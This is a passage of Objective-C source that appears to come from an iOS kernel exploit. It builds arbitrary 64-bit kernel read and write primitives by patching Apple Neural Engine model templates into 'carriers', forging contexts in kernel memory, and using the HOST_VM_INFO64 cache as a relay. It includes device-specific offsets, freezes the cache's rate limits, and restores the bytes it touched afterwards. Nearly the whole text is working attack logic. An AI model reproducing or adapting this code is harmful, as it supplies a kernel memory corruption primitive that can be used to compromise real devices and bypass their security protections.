    NSCAssert(controlCount <= sizeof(controls) / sizeof(controls[0]),
              @"exact control write table overflow");
    uint64_t controlsStart = mach_absolute_time();
    [self emit:[NSString stringWithFormat:
        @"EXACT_WRITE PLAN target=%@ value=%@ context=%@ procedure=%@ controls=%lu",
        Hex64(address), Hex64(value), Hex64(context), Hex64(procedure),
        (unsigned long)controlCount]];
    for (NSUInteger i = 0;
         i < controlCount; ++i) {
        uint64_t controlStart = mach_absolute_time();
        BOOL h12SmallControl = h12DirectZero &&
            controls[i].value == 1 &&
            (controls[i].address == procedure + 0xa0 ||
             controls[i].address == procedure + 0x1f0);
        BOOL controlWritten = h12SmallControl ?
            [self write64MaxAtAddress:controls[i].address
                                value:controls[i].value error:error] :
            [self bootstrapWrite64AtAddress:controls[i].address
                                      value:controls[i].value error:error];
        if (!controlWritten) {
            _exactScratchReady = NO;
            return NO;
        }
        [self emit:[NSString stringWithFormat:
            @"EXACT_WRITE PROGRESS phase=control current=%lu total=%lu pointer=%@ value=%@ field_ms=%llu elapsed_ms=%llu",
            (unsigned long)(i + 1), (unsigned long)controlCount,
            Hex64(controls[i].address), Hex64(controls[i].value),
            ElapsedMilliseconds(controlStart),
            ElapsedMilliseconds(exactStart)]];
    }
    uint64_t controlsMs = ElapsedMilliseconds(controlsStart);
    // H18 reports a completed bootstrap load before its final stores are
    // necessarily visible.  On a repeated exact invocation, procedure+0x40's
    // vector current still contained the prior post-append cursor when the
    // carrier started, so d395a8 treated it as full and attempted to free the
    // forged end pointer.  Let every control store, especially logVector+0x10,
    // become visible before consuming the graph.
    if (_profile->zeroMapCount == 2) {
        usleep(1200 * 1000);
        [self emit:@"EXACT_WRITE CONTROL_SETTLE h18_pre_carrier_ms=1200"];
    }

    if (_exactWriteTemplate.length != 81920 ||
        Read64(_exactWriteTemplate, 0xd8) != 0x33c0 ||
        Read32(_exactWriteTemplate, 0xec) != 406 ||
        Read32(_exactWriteTemplate, 0xbcc) != 126 ||
        Read32(_exactWriteTemplate, 0xbd0) != 0x3000 ||
        Read32(_exactWriteTemplate, 0x6600) != 97 ||
        Read32(_exactWriteTemplate, 0x6734) != 98 ||
        Read32(_exactWriteTemplate, 0x6d38) != 103 ||
        Read32(_exactWriteTemplate, 0x6e6c) != 104 ||
        Read32(_exactWriteTemplate, 0x6fa0) != 165 ||
        Read32(_exactWriteTemplate, 0x70d4) != 166 ||
        Read32(_exactWriteTemplate, 0x6638) != 0 ||
        Read32(_exactWriteTemplate, 0x676c) != 0 ||
        Read32(_exactWriteTemplate, 0x6d70) != 0 ||
        Read32(_exactWriteTemplate, 0x6ea4) != 0 ||
        Read32(_exactWriteTemplate, 0x6fd8) != 0 ||
        Read32(_exactWriteTemplate, 0x710c) != 0 ||
        Read32(_exactWriteTemplate, 0x71dc) != 0x675 ||
        Read32(_exactWriteTemplate, 0x71e0) != 0 ||
        Read32(_exactWriteTemplate, 0x71e4) != 0x676 ||
        Read32(_exactWriteTemplate, 0x71e8) != 0 ||
        Read64(_exactWriteTemplate, 0x5158) != 0xf8) {
        _exactScratchReady = NO;
        return [self fail:@"write64_exact template scalar mismatch"
                         code:29 error:error];
    }
    NSMutableData *model = [_exactWriteTemplate mutableCopy];
    const BOOL literalOneProbe =
        [NSProcessInfo.processInfo.arguments
            containsObject:@"--exact-literal-one-probe"];
    // H16 reloads the caller's procedure pointer from main-sp+0xe0, while
    // H18 reloads it from main-sp+0xd8.  Each output plane advances four
    // bytes, so the persistent caller-stack overwrite moves back two planes
    // on H18.  The callee-saved x22/x19 lanes remain 97/98 and 103/104.
    const BOOL h18ExactLayout = _profile->zeroMapCount == 2;
    const uint32_t callerProcedureLowPlane = h18ExactLayout ? 163 : 165;
    const uint32_t callerProcedureHighPlane =
        callerProcedureLowPlane + 1;
    BOOL patched =
        Write32(model, 0x6638, (uint32_t)context) &&
        Write32(model, 0x676c, (uint32_t)(context >> 32)) &&
        Write32(model, 0x6d70, (uint32_t)procedure) &&
        Write32(model, 0x6ea4, (uint32_t)(procedure >> 32)) &&
        Write32(model, 0x6fd8, (uint32_t)procedure) &&
        Write32(model, 0x710c, (uint32_t)(procedure >> 32)) &&
        Write32(model, 0x6fa0, callerProcedureLowPlane) &&
        Write32(model, 0x70d4, callerProcedureHighPlane) &&
        (!literalOneProbe || Write32(model, 0x71e0, 1)) &&
        Write64(model, 0x5158, 0);
    if (!patched) {
        _exactScratchReady = NO;
        return [self fail:@"write64_exact model patch failed"
                         code:29 error:error];
    }

    [self emit:[NSString stringWithFormat:
        @"write64_exact begin target=%@ value=%@ planes=%u/%u/%u/%u/%u/%u literal_one_probe=%d",
        Hex64(address), Hex64(value), 97, 98, 103, 104,
        callerProcedureLowPlane, callerProcedureHighPlane, literalOneProbe]];
    uint64_t carrierStart = mach_absolute_time();
    KRWModelLoadResult *result = [_transport loadModelData:model
        tag:[NSString stringWithFormat:@"exact-%016llx-%016llx",
            address, value] error:error];
    [self emit:[NSString stringWithFormat:
        @"write64_exact transport loaded=%d exception=%d handle=%llu inputs=%u outputs=%u error=%@ allow_completed=%d",
        result.loaded, result.exceptionRaised, result.programHandle,
        result.numInputs, result.numOutputs,
        result.errorChain ?: @"missing-result", _allowCompletedExactLoad]];
    BOOL h18Completed = _allowCompletedExactLoad &&
        _profile->zeroMapCount == 2 && result &&
        !result.exceptionRaised && result.loaded && result.programHandle != 0 &&
        result.numInputs == 16 && result.numOutputs == 2 && !result.loadError;
    BOOL completed = h18Completed || [self acceptsCompletedModelLoad:result];
    if (!result || (!completed &&
        ![self expectedFailResult:result op:@"write64_exact" error:error])) {
        _exactScratchReady = NO;
        if (!result && error && !*error) {
            [self fail:@"write64_exact transport failure" code:29 error:error];
        }
        return NO;
    }
    uint64_t carrierMs = ElapsedMilliseconds(carrierStart);
    [self emit:[NSString stringWithFormat:
        @"write64_exact PASS target=%@ value=%@ transport=%@ transient_target_zero=0 controls_ms=%llu carrier_ms=%llu total_ms=%llu",
        Hex64(address), Hex64(value),
        completed ? @"loaded" : @"post-store-reject", controlsMs, carrierMs,
        ElapsedMilliseconds(exactStart)]];
    // Every direct exact invocation borrows the read graph's aux/envelope
    // links for its descriptor vector. Force the next read to republish the
    // complete graph instead of retargeting a context whose links were lost.
    _readContextReady = NO;
    return YES;
}

- (BOOL)write64AtAddress:(uint64_t)address
                    value:(uint64_t)value
                    error:(NSError **)error {
    if (!(self.capabilities & KRWCapabilityArbitraryMappedWrite)) {
        return [self fail:
            @"write64 is unavailable: this profile has no sealed arbitrary-write carrier"
                         code:72 error:error];
    }
    return [self write64ExactAtAddress:address value:value error:error];
}

#pragma mark - Read relay

- (BOOL)prepareReadContextForTarget:(uint64_t)address
                              error:(NSError **)error {
    uint64_t setupStart = mach_absolute_time();
    uint64_t targetEnd = 0;
    if (!IsCanonicalKernelAddress(address) || (address & 3) || address < 0x40 ||
        __builtin_add_overflow(address, 0x30ULL, &targetEnd) ||
        !IsCanonicalKernelAddress(targetEnd)) {
        return [self fail:[NSString stringWithFormat:
            @"bootstrap read target is not a canonical guarded address: %@",
            Hex64(address)]
                         code:30 error:error];
    }

    uint64_t f = self.scratchAddress;
    uint64_t childA = f + kScratchChildAOffset;
    uint64_t childB = f + kScratchChildBOffset;
    const BOOL h12NativeReadCarrier = UsesH12NativeReadCarrier(_profile);
    uint64_t aux = f + kScratchAuxOffset;
    uint64_t counter = _profile->traceRingCounter + self.slide;
    uint64_t envelope = address - 0x40;
    uint64_t scratchEnd = 0;
    uint64_t staticScratchEnd = 0;
    uint64_t readEnd = 0;
    uint64_t childEnd = 0;
    const BOOL hasPostObjectLink =
        _profile->readPostObjectLinkOffset != 0;
    const BOOL resetTraceCounter =
        !__builtin_add_overflow(_profile->scratchBase,
                                _profile->scratchSize,
                                &staticScratchEnd) &&
        _profile->scratchBase < _profile->traceRingCounter &&
        staticScratchEnd > _profile->traceRingBase;
    const NSUInteger totalLoads =
        (hasPostObjectLink ? 25 : 21) - (resetTraceCounter ? 0 : 1) -
        (h12NativeReadCarrier ? 12 : 0);
    if (h12NativeReadCarrier) {
        uint64_t relay = 0;
        uint64_t relayEnd = 0;
        if (__builtin_add_overflow(_profile->hostVMInfo64DataBase,
                                   self.slide, &relay) ||
            __builtin_add_overflow(relay, _profile->hostVMInfo64Size,
                                   &relayEnd) ||
            __builtin_add_overflow(relay, 0x28ULL, &aux) ||
            aux + 0x4c > relayEnd) {
            return [self fail:@"H11 read-gate relay is outside HOST_VM_INFO64"
                             code:31 error:error];
        }
    }
    if (hasPostObjectLink &&
        ((_profile->readPostObjectLinkOffset & 7) != 0 ||
         _profile->readPostObjectLinkOffset >
             kReadAuxLinkOffset - 2 * sizeof(uint64_t))) {
        return [self fail:@"profile read post-object pair is outside the forged context"
                         code:31 error:error];
    }
    if (__builtin_add_overflow(f, _profile->scratchSize, &scratchEnd) ||
        __builtin_add_overflow(f, 0x2758ULL, &readEnd) ||
        __builtin_add_overflow(f, 0x6faULL, &childEnd) ||
        readEnd > scratchEnd || childEnd > scratchEnd) {
        return [self fail:@"forged context exceeds pinned writable scratch"
                         code:31 error:error];
    }
    [self emit:[NSString stringWithFormat:
        @"READ_SETUP PLAN target=%@ envelope=%@ context=%@ aux=%@ counter=%@ loads=%lu post_link=0x%x",
        Hex64(address), Hex64(envelope), Hex64(f), Hex64(aux),
        Hex64(counter), (unsigned long)totalLoads,
        _profile->readPostObjectLinkOffset]];

    if (_readContextReady) {
        uint64_t retargetStart = mach_absolute_time();
        NSUInteger retargetLoads = 0;
        if (resetTraceCounter) {
            if (![self zero64AtAddress:counter error:error]) return NO;
            retargetLoads = 1;
        }
        if (_readContextEnvelope != envelope) {
            if (hasPostObjectLink) {
                uint64_t postObjectLink =
                    f + _profile->readPostObjectLinkOffset;
                if (![self bootstrapWrite64AtAddress:
                        postObjectLink + sizeof(uint64_t)
                                               value:envelope
                                               error:error]) return NO;
                retargetLoads += 2;
            }
            if (![self bootstrapWrite64AtAddress:f + kReadEnvelopeOffset
                                           value:envelope
                                           error:error]) return NO;
            retargetLoads += 2;
            _readContextEnvelope = envelope;
        }
        [self emit:[NSString stringWithFormat:
            @"READ_SETUP RETARGET context=%@ target=%@ loads=%lu elapsed_ms=%llu",
            Hex64(f), Hex64(address), (unsigned long)retargetLoads,
            ElapsedMilliseconds(retargetStart)]];
        return YES;
    }

    // Profiles that still place scratch in the graphics trace tail reset its
    // index first. H11 uses kernel linker padding, so it must not mutate that
    // unrelated live trace state. Only fields proven reachable from the
    // ca6d24 success path are written after this point.
    NSUInteger completedLoads = 0;
    if (resetTraceCounter) {
        if (![self zero64AtAddress:counter error:error]) return NO;
        completedLoads = 1;
    }
    [self emit:[NSString stringWithFormat:
        @"READ_SETUP PROGRESS phase=reset current=%lu total=%lu pointer=%@ skipped=%d elapsed_ms=%llu",
        (unsigned long)completedLoads, (unsigned long)totalLoads,
        Hex64(counter), !resetTraceCounter,
        ElapsedMilliseconds(setupStart)]];
    const uint64_t zeroFields[] = {
        f + 0xa0, f + 0xb0, f + 0xf0, f + 0x218, f + 0x238,
        childA + 0x198,
        childB + 0x40, childB + 0x60,
        aux + 0xa0, aux + 0xa8,
    };
    // H12's native zero carrier is transient: after the store, its successful
    // completion can republish small parser values into the target. The exact
    // build's linker tail is zero-filled by the Mach-O loader and has no
    // runtime owner, so preserve those zeros instead of "arming" them with a
    // carrier that would turn a post-copy null check into a bad pointer.
    const NSUInteger zeroFieldCount = h12NativeReadCarrier ? 0 :
        sizeof(zeroFields) / sizeof(zeroFields[0]);
    for (NSUInteger i = 0; i < zeroFieldCount; ++i) {
        if (![self zero64AtAddress:zeroFields[i] error:error]) return NO;
        ++completedLoads;
        if (i == 2 || i == 6 || i + 1 == zeroFieldCount) {
            [self emit:[NSString stringWithFormat:
                @"READ_SETUP PROGRESS phase=zero current=%lu total=%lu pointer=%@ elapsed_ms=%llu",
                (unsigned long)completedLoads, (unsigned long)totalLoads,
                Hex64(zeroFields[i]),
                ElapsedMilliseconds(setupStart)]];
        }
    }
    if (![self bootstrapWrite64AtAddress:f + 0x28 value:childA error:error]) return NO;
    completedLoads += 2;
    [self emit:[NSString stringWithFormat:
        @"READ_SETUP PROGRESS phase=links current=%lu total=%lu pointer=%@ elapsed_ms=%llu",
        (unsigned long)completedLoads, (unsigned long)totalLoads,
        Hex64(f + 0x28),
        ElapsedMilliseconds(setupStart)]];
    if (![self bootstrapWrite64AtAddress:f + 0x30 value:childB error:error]) return NO;
    completedLoads += 2;
    [self emit:[NSString stringWithFormat:
        @"READ_SETUP PROGRESS phase=links current=%lu total=%lu pointer=%@ elapsed_ms=%llu",
        (unsigned long)completedLoads, (unsigned long)totalLoads,
        Hex64(f + 0x30),
        ElapsedMilliseconds(setupStart)]];
    if (!h12NativeReadCarrier) {
        if (![self bootstrapWrite64AtAddress:aux + 0x48
                                       value:0x100 error:error]) return NO;
        completedLoads += 2;
        [self emit:[NSString stringWithFormat:
            @"READ_SETUP PROGRESS phase=links current=%lu total=%lu pointer=%@ elapsed_ms=%llu",
            (unsigned long)completedLoads, (unsigned long)totalLoads,
            Hex64(aux + 0x48),
            ElapsedMilliseconds(setupStart)]];
    }
    if (hasPostObjectLink) {
        uint64_t postObjectLink = f + _profile->readPostObjectLinkOffset;
        if (![self bootstrapWrite64AtAddress:postObjectLink
                                       value:aux error:error]) return NO;
        if (![self bootstrapWrite64AtAddress:postObjectLink + sizeof(uint64_t)
                                       value:envelope error:error]) return NO;
        completedLoads += 4;
        [self emit:[NSString stringWithFormat:
            @"READ_SETUP PROGRESS phase=post-pair current=%lu total=%lu root=%@ aux=%@ envelope=%@ elapsed_ms=%llu",
            (unsigned long)completedLoads, (unsigned long)totalLoads,
            Hex64(postObjectLink), Hex64(aux), Hex64(envelope),
            ElapsedMilliseconds(setupStart)]];
    }
    _exactDescriptorVectorNeedsRepair = YES;
    if (![self bootstrapWrite64AtAddress:f + kReadAuxLinkOffset
                                   value:aux error:error]) return NO;
    completedLoads += 2;
    [self emit:[NSString stringWithFormat:
        @"READ_SETUP PROGRESS phase=links current=%lu total=%lu pointer=%@ elapsed_ms=%llu",
        (unsigned long)completedLoads, (unsigned long)totalLoads,
        Hex64(f + kReadAuxLinkOffset), ElapsedMilliseconds(setupStart)]];
    if (![self bootstrapWrite64AtAddress:f + kReadEnvelopeOffset
                                   value:envelope error:error]) return NO;
    _readContextEnvelope = envelope;
    _readContextReady = YES;
    [self emit:[NSString stringWithFormat:
        @"READ_SETUP READY context=%@ aux=%@ target=%@ loads=%lu elapsed_ms=%llu",
        Hex64(f), Hex64(aux), Hex64(address), (unsigned long)totalLoads,
        ElapsedMilliseconds(setupStart)]];
    return YES;
}

- (BOOL)read64AtAddress:(uint64_t)address
                   value:(uint64_t *)value
                   error:(NSError **)error {
    return [self bootstrapRead64AtAddress:address value:value error:error];
}

- (BOOL)bootstrapRead64AtAddress:(uint64_t)address
                            value:(uint64_t *)value
                            error:(NSError **)error {
    uint64_t readStart = mach_absolute_time();
    if (!self.ready && ![self initializeWithError:error]) return NO;
    if (![self prepareReadContextForTarget:address error:error]) return NO;
    const BOOL h12NativeReadCarrier =
        UsesH12NativeReadCarrier(_profile);
    uint64_t setupMs = ElapsedMilliseconds(readStart);
    if ((h12NativeReadCarrier &&
         (!_nativeReadLayoutReady ||
          !H12NativeReadCarrierMatchesProfile(
              _readTemplate, _profile, &_nativeReadLayout))) ||
        (!h12NativeReadCarrier &&
         (!_genericReadLayoutReady ||
          !GenericReadCarrierMatchesProfile(
              _readTemplate, _profile, &_genericReadLayout)))) {
        return [self fail:@"read template scalar mismatch" code:32 error:error];
    }

    uint64_t relay = 0;
    uint64_t control = 0;
    uint64_t relayEnd = 0;
    uint64_t imageEnd = 0;
    if (__builtin_add_overflow(_profile->hostVMInfo64DataBase, self.slide,
                               &relay) ||
        __builtin_add_overflow(_profile->hostVMInfo64ControlBase, self.slide,
                               &control) ||
        __builtin_add_overflow(relay, _profile->hostVMInfo64Size, &relayEnd) ||
        __builtin_add_overflow(self.runtimeKernelBase, _profile->imageSize,
                               &imageEnd) ||
        relay < 0x48 || relayEnd > imageEnd || control < self.runtimeKernelBase ||
        control + 0x18 > imageEnd) {
        return [self fail:@"HOST_VM_INFO64 relay address invariant failed"
                         code:33 error:error];
    }
    // Keep every store through the profiled result register inside the owned
    // HOST_VM_INFO64 snapshot. 24B156 uses the enclosing frame's saved x27
    // (planes 235/236), while
    // 24A94425 writes its result object through saved x26 (planes 237/238).
    // Both callers place the returned halves at +0x48/+0x90, and all six
    // potentially touched qwords are captured below.
    uint64_t forgedReadSink = relay;
    uint32_t readSinkLowPlane = _profile->readSinkLowPlane;
    uint32_t readSinkHighPlane = _profile->readSinkHighPlane;
    uint32_t readContextLowPlane = 251;
    uint32_t readContextHighPlane = readContextLowPlane + 1;
    if (readSinkHighPlane != readSinkLowPlane + 1 ||
        (h12NativeReadCarrier ? readSinkLowPlane != 235 :
         (readSinkLowPlane != 235 && readSinkLowPlane != 237))) {
        return [self fail:@"profile read sink planes are unsupported"
                         code:34 error:error];
    }

    NSMutableData *model = [_readTemplate mutableCopy];
    BOOL patched = NO;
    if (h12NativeReadCarrier) {
        // The exact-build carrier must keep four m00 records adjacent. The
        // profile match above also prevents the unsafe immediate-frame
        // 87/88/103/104 diagnostic carrier from reaching the device.
        patched = PatchH12NativeReadCarrier(
            _readTemplate, model, _profile, &_nativeReadLayout,
            forgedReadSink, self.scratchAddress);
    } else {
        patched = PatchGenericReadCarrier(
            _readTemplate, model, _profile, &_genericReadLayout,
            forgedReadSink, self.scratchAddress);
    }
    if (!patched) return [self fail:@"read model patch failed" code:34 error:error];

    // Sixteen back-to-back calls exceed the kernel's observed 2..10 request
    // cap. The returned bytes therefore equal slot 1's static cache. Normal
    // reads freeze its rate-limit bookkeeping. The diagnostic prime-only path
    // deliberately stays inside the natural one-second cache window instead,
    // so it never writes the live control record.
    uint64_t preflightStart = mach_absolute_time();
    kern_return_t hostReturn = KERN_FAILURE;
    mach_msg_type_number_t hostCount = 0;
    NSData *primeSnapshot = HostVMInfo64Copy(kHostVMInfo64PrimeCalls,
                                             &hostReturn, &hostCount);
    if (!primeSnapshot) {
        return [self fail:[NSString stringWithFormat:
            @"HOST_VM_INFO64 prime failed kr=0x%x count=%u",
            hostReturn, hostCount] code:35 error:error];
    }

    NSData *relayBefore = primeSnapshot;
    if (!_readPrimeOnly) {
        NSError *freezeError = nil;
        BOOL freezeLast = [self write64MaxAtAddress:control
                                              value:UINT64_MAX
                                              error:&freezeError];
        BOOL freezeCurrent = freezeLast &&
            [self write64MaxAtAddress:control + 8 value:0x100
                                error:&freezeError];
        if (!freezeCurrent) {
            NSError *ignored = nil;
            [self zero64AtAddress:control + 8 error:&ignored];
            [self zero64AtAddress:control error:&ignored];
            return [self fail:[NSString stringWithFormat:
                @"HOST_VM_INFO64 cache freeze failed: %@",
                freezeError.localizedDescription ?: @"unknown"]
                             code:36 error:error];
        }

        // Take the restore baseline after the control record is frozen.
        relayBefore = HostVMInfo64Copy(1, &hostReturn, &hostCount);
        if (!relayBefore) {
            NSError *ignored = nil;
            [self zero64AtAddress:control + 8 error:&ignored];
            [self zero64AtAddress:control error:&ignored];
            return [self fail:[NSString stringWithFormat:
                @"HOST_VM_INFO64 frozen baseline failed kr=0x%x count=%u",
                hostReturn, hostCount] code:37 error:error];
        }
    }
    if (h12NativeReadCarrier) {
        // The H11 consumer reads its admission count from aux + 0x48. Point
        // aux at the owned relay's naturally zero +0x70 word, which is part
        // of the stable HOST_VM_INFO64 snapshot, rather than relying on an
        // unobservable write into the forged context.
        uint32_t gateCount = Read32(relayBefore, 0x70);
        [self emit:[NSString stringWithFormat:
            @"H12_COUNT relay=%@ aux=%@ count=0x%08x accepted=%d",
            Hex64(relay), Hex64(relay + 0x28), gateCount,
            gateCount <= 0x100]];
        if (gateCount > 0x100) {
            NSError *ignored = nil;
            if (!_readPrimeOnly) {
                [self zero64AtAddress:control + 8 error:&ignored];
                [self zero64AtAddress:control error:&ignored];
            }
            return [self fail:@"H11 read-gate count exceeds 0x100"
                             code:37 error:error];
        }
    }
    if (_diagnosticReadPoison) {
        static const uint64_t kLowLanePoison = 0x9e3779b9deadbeefULL;
        static const uint64_t kHighLanePoison = 0x243f6a88feedfaceULL;
        NSError *poisonError = nil;
        BOOL lowPoisoned = [self bootstrapWrite64AtAddress:relay + 0x48
                                                     value:kLowLanePoison
                                                     error:&poisonError];
        BOOL highPoisoned = lowPoisoned &&
            [self bootstrapWrite64AtAddress:relay + 0x90
                                       value:kHighLanePoison
                                       error:&poisonError];
        if (!highPoisoned) {
            NSError *ignored = nil;
            if (relayBefore) {
                [self bootstrapWrite64AtAddress:relay + 0x48
                                           value:Read64(relayBefore, 0x48)
                                           error:&ignored];
                [self bootstrapWrite64AtAddress:relay + 0x90
                                           value:Read64(relayBefore, 0x90)
                                           error:&ignored];
            }
            [self zero64AtAddress:control + 8 error:&ignored];
            [self zero64AtAddress:control error:&ignored];
            return [self fail:[NSString stringWithFormat:
                @"HOST_VM_INFO64 diagnostic poison failed: %@",
                poisonError.localizedDescription ?: @"unknown"]
                             code:37 error:error];
        }
        [self emit:[NSString stringWithFormat:
            @"KREAD DIAGNOSTIC_POISON relay=%@ decoded=%@",
            Hex64(relay), Hex64(0xfeedfacedeadbeefULL)]];
    }
    BOOL beforeSaved = DurableWriteData(
        [self relayArtifactURL:@"krw-relay-before.bin"], relayBefore);

    [self emit:[NSString stringWithFormat:
        @"kread64 begin target=%@ relay=%@ control=%@ planes=%u/%u/%u/%u direct-copyout baseline_low=0x%08x baseline_high=0x%08x carrier_sha=%s baseline_saved=%d profiled_sink=1 redirect_route=%@ cache_mode=%@ setup_ms=%llu preflight_ms=%llu",
        Hex64(address), Hex64(relay), Hex64(control),
        readSinkLowPlane, readSinkHighPlane,
        readContextLowPlane, readContextHighPlane,
        Read32(relayBefore, 0x48),
        Read32(relayBefore, 0x90), _profile->readTemplateSHA256, beforeSaved,
        h12NativeReadCarrier ? @"h12_native_contiguous4" : @"native_pair",
        _readPrimeOnly ? @"prime-only" : @"frozen", setupMs,
        ElapsedMilliseconds(preflightStart)]];
    uint64_t preflightMs = ElapsedMilliseconds(preflightStart);
    NSError *transportError = nil;
    uint64_t carrierStart = mach_absolute_time();
    KRWModelLoadResult *result = [_transport loadModelData:model
        tag:[NSString stringWithFormat:@"read-%016llx", address]
        error:&transportError];
    uint64_t carrierMs = ElapsedMilliseconds(carrierStart);

    kern_return_t copyoutReturn = KERN_FAILURE;
    mach_msg_type_number_t copyoutCount = 0;
    NSData *relayAfter = HostVMInfo64Copy(1, &copyoutReturn, &copyoutCount);
    BOOL afterSaved = relayAfter && DurableWriteData(
        [self relayArtifactURL:@"krw-relay-after.bin"], relayAfter);
    uint64_t decoded = relayAfter ?
        ((uint64_t)Read32(relayAfter, 0x90) << 32) |
            Read32(relayAfter, 0x48) : 0;
    [self emit:[NSString stringWithFormat:
        @"KREAD RAW observed=%@ target=%@ bootstrap_restore=%d",
        Hex64(decoded), Hex64(address), _bootstrapRestoreOnly]];

    // Bounded disassembly shows six potentially touched qwords relative to
    // the profiled result sink: +0, +0x48, +0x90, +0xa0, +0xa8 and +0xc0.
    // Snapshot and restore all six even when an invocation preserves one.
    // Restore result-bearing qwords last.  On H18 a later ANE cleanup load can
    // republish the combined high/count qword at +0x90 while the metadata
    // restores are still running; no model load follows the final +0x90
    // restore before the frozen-cache verification snapshot.
    const NSUInteger restoreOffsets[] = {0, 0xa0, 0xa8, 0xc0, 0x48, 0x90};
    BOOL restoreIssued = YES;
    NSError *firstRestoreError = nil;
    uint64_t restoreStart = mach_absolute_time();
    NSData *relayRestored = nil;
    BOOL restoreVerified = NO;
    BOOL resetCurrent = YES;
    BOOL resetLast = YES;
    BOOL controlsRearmed = NO;
    NSError *resetCurrentError = nil;
    NSError *resetLastError = nil;
    const BOOL profileReadOnly =
        (self.capabilities & KRWCapabilityArbitraryMappedWrite) == 0;
    const BOOL needsAsyncReadSettle =
        readSinkLowPlane == 237 || UsesComposedExactWrite(_profile);
    if (_readPrimeOnly) {
        // Once the one-second window expires, a normal query recomputes and
        // republishes the cache without any kernel-memory control writes.
        usleep(1250 * 1000);
        relayRestored = HostVMInfo64Copy(1, &hostReturn, &hostCount);
        restoreIssued = relayRestored != nil;
        controlsRearmed = restoreIssued;
        if (relayRestored && relayAfter) {
            for (NSUInteger i = 0;
                 i < sizeof(restoreOffsets) / sizeof(restoreOffsets[0]); ++i) {
                NSUInteger offset = restoreOffsets[i];
                if (Read64(relayRestored, offset) !=
                    Read64(relayAfter, offset)) {
                    restoreVerified = YES;
                    break;
                }
            }
        }
    } else {
        // H18 completes the read program asynchronously after loadModelData
        // returns. H12 also showed late +0xa0/+0xa8/+0xc0 stores after its
        // first composed restore batch. Waiting before any restore prevents
        // that cleanup from republishing owned relay bytes.
        if (needsAsyncReadSettle) {
            usleep(900 * 1000);
            [self emit:[NSString stringWithFormat:
                @"KREAD RESTORE_SETTLE profile=%s pre_restore_ms=900",
                _profile->identifier]];
        }
        for (NSUInteger i = 0;
             i < sizeof(restoreOffsets) / sizeof(restoreOffsets[0]); ++i) {
            NSUInteger offset = restoreOffsets[i];
            NSError *oneError = nil;
            // Profiles without a safe direct-exact graph restore the owned
            // relay through the bounded bootstrap carrier. H18 alone needs
            // the batch visibility settle below.
            BOOL composedExact = UsesComposedExactWrite(_profile);
            BOOL oneRestored =
                (_bootstrapRestoreOnly || composedExact || profileReadOnly) ?
                [self bootstrapWrite64AtAddress:relay + offset
                                          value:Read64(relayBefore, offset)
                                          error:&oneError] :
                [self write64ExactAtAddress:relay + offset
                                      value:Read64(relayBefore, offset)
                                      error:&oneError];
            if (!oneRestored) {
                restoreIssued = NO;
                if (!firstRestoreError) firstRestoreError = oneError;
            }
            [self emit:[NSString stringWithFormat:
                @"KREAD RESTORE current=%lu total=6 pointer=%@ elapsed_ms=%llu",
                (unsigned long)(i + 1), Hex64(relay + offset),
                ElapsedMilliseconds(restoreStart)]];
        }
        // A composed restore can return before its final stores are visible.
        // The metadata restores have time to land while later restores are
        // issued, but +0x48/+0x90 are last and need their own completion
        // window before comparing the frozen snapshot.
        if (needsAsyncReadSettle) {
            usleep(900 * 1000);
            [self emit:[NSString stringWithFormat:
                @"KREAD RESTORE_SETTLE profile=%s post_restore_ms=900",
                _profile->identifier]];
        }
        relayRestored = HostVMInfo64Copy(1, &hostReturn, &hostCount);
        restoreVerified = restoreIssued && relayRestored &&
            RelayBytesEqual(relayBefore, relayRestored,
                            _profile->hostVMInfo64Size);
        // A completed read can republish owned lanes after the first restore
        // batch. Compare the snapshot, reapply only differing qwords, and
        // bound the retry count.
        if (needsAsyncReadSettle && restoreIssued && relayRestored &&
            !restoreVerified) {
            for (NSUInteger attempt = 1;
                 attempt <= 2 && restoreIssued && !restoreVerified;
                 ++attempt) {
                NSUInteger retryCount = 0;
                for (NSUInteger i = 0;
                     i < sizeof(restoreOffsets) / sizeof(restoreOffsets[0]);
                     ++i) {
                    NSUInteger offset = restoreOffsets[i];
                    if (Read64(relayRestored, offset) ==
                        Read64(relayBefore, offset)) continue;
                    ++retryCount;
                    NSError *oneError = nil;
                    BOOL oneRestored = [self bootstrapWrite64AtAddress:
                        relay + offset value:Read64(relayBefore, offset)
                        error:&oneError];
                    if (!oneRestored) {
                        restoreIssued = NO;
                        if (!firstRestoreError) firstRestoreError = oneError;
                        break;
                    }
                    [self emit:[NSString stringWithFormat:
                        @"KREAD RESTORE_RETRY attempt=%lu pointer=%@ expected=%@",
                        (unsigned long)attempt, Hex64(relay + offset),
                        Hex64(Read64(relayBefore, offset))]];
                }
                if (!restoreIssued) break;
                usleep(900 * 1000);
                relayRestored = HostVMInfo64Copy(1, &hostReturn, &hostCount);
                restoreVerified = relayRestored &&
                    RelayBytesEqual(relayBefore, relayRestored,
                                    _profile->hostVMInfo64Size);
                [self emit:[NSString stringWithFormat:
                    @"KREAD RESTORE_RETRY_RESULT attempt=%lu fields=%lu verified=%d",
                    (unsigned long)attempt, (unsigned long)retryCount,
                    restoreVerified]];
            }
        }
        resetCurrent = [self zero64AtAddress:control + 8
                                        error:&resetCurrentError];
        resetLast = [self zero64AtAddress:control error:&resetLastError];
        if (h12NativeReadCarrier && resetCurrent && resetLast) {
            // H12's successful native zero program can finish publishing
            // parser bookkeeping after loadModelData returns. Do not sample
            // the rearmed cache in that completion window.
            usleep(900 * 1000);
            [self emit:@"KREAD REARM_SETTLE profile=iphone12,1-24B156 ms=900"];
        }
        NSData *relayRearmed = resetCurrent && resetLast ?
            HostVMInfo64Copy(1, &hostReturn, &hostCount) : nil;
        controlsRearmed = relayRearmed != nil;
        if (h12NativeReadCarrier && relayRearmed) {
            // The composed restore loads themselves publish fresh H11
            // bookkeeping into +0xa0/+0xa8/+0xc0.  Those words therefore
            // cannot equal the frozen pre-read snapshot.  Resetting the
            // HOST_VM_INFO64 controls makes the owning subsystem rebuild the
            // relay. Freeze that freshly rebuilt snapshot before comparing:
            // unfrozen vm_statistics64 counters are live and need not remain
            // byte-identical even across adjacent calls.
            NSError *refreshFreezeError = nil;
            BOOL refreshFreezeLast = [self write64MaxAtAddress:control
                                                          value:UINT64_MAX
                                                          error:&refreshFreezeError];
            BOOL refreshFreezeCurrent = refreshFreezeLast &&
                [self write64MaxAtAddress:control + 8 value:0x100
                                    error:&refreshFreezeError];
            NSData *relayRearmedCheck = refreshFreezeCurrent ?
                HostVMInfo64Copy(1, &hostReturn, &hostCount) : nil;
            restoreVerified = refreshFreezeCurrent && relayRearmedCheck &&
                RelayBytesEqual(relayRearmed, relayRearmedCheck,
                                _profile->hostVMInfo64Size);
